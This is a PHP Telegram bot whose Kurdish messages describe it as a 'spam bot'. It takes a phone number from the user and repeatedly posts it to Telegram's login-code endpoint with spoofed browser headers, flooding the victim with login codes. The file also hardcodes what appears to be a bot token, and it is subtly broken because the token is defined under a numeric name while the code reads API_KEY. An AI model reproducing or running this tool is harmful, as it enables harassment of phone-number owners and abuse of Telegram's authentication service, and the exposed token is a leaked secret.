<?php
ob_start();
error_reporting(0);
define("5071160578", '8698327068:AAFGLEiLcDRWfISclHiJm62W2AGiqFlqTDI');

function bot($method, $datas = []){
    $url = "https://api.telegram.org/bot" . API_KEY . "/$method";
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $datas); 
    $res = curl_exec($ch);
    if (curl_error($ch)) {
        var_dump(curl_error($ch));
    } else {
        return json_decode($res);
    }
}

$update = json_decode(file_get_contents('php://input'));
$message = $update->message;
$text = $message->text;
$chat_id = $message->chat->id;
$name = $message->from->first_name;
$user = $message->from->username;
$message_id = $update->message->message_id;
$from_id = $update->message->from->id;

if($text == "/start"){
bot('sendMessage',[
'chat_id'=>$chat_id,
'text'=>"*بۆتی سپامی  تیلیگرام 

تەنها دەبێ ڕەقەمەکە بنێرە 
بەم جۆرە  ( +9647xxxxxxxxxx )*", 
'parse_mode' => "Markdown",
]);
} else {
$headers = [
        'authority: my.telegram.org',
        'accept: application/json, text/javascript, */*; q=0.01',
        'accept-language: ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
        'content-type: application/x-www-form-urlencoded; charset=UTF-8',
        'origin: https://my.telegram.org',
        'referer: https://my.telegram.org/auth',
        'sec-ch-ua: "Not:A-Brand";v="99", "Chromium";v="112"',
        'sec-ch-ua-mobile: ?1',
        'sec-ch-ua-platform: "Android"',
        'sec-fetch-dest: empty',
        'sec-fetch-mode: cors',
        'sec-fetch-site: same-origin',
        'user-agent: Mozilla/5.0 (Linux; Android 12; M2004J19C) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Mobile Safari/537.36',
        'x-requested-with: XMLHttpRequest',
];

$data = ['phone' => $text];
$ch = curl_init('https://my.telegram.org/auth/send_password');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
$response = curl_exec($ch);    
if(curl_errno($ch)) {
$error = curl_error($ch);
bot('sendMessage',[
'chat_id'=>$chat_id,
'text'=>"*هەڵەیەک ڕیویدا یان تیلیگرامی لەسەر نییە : $text*", 
'parse_mode' => "Markdown",
]);
} else {
bot('sendMessage',[
'chat_id'=>$chat_id,
'text'=>"*سپام نێردرا گەر دەتەوێ دوبارە سپام بکەی /start داگرە : $text*", 
'parse_mode' => "Markdown",
]);
}
curl_close($ch);
}
?>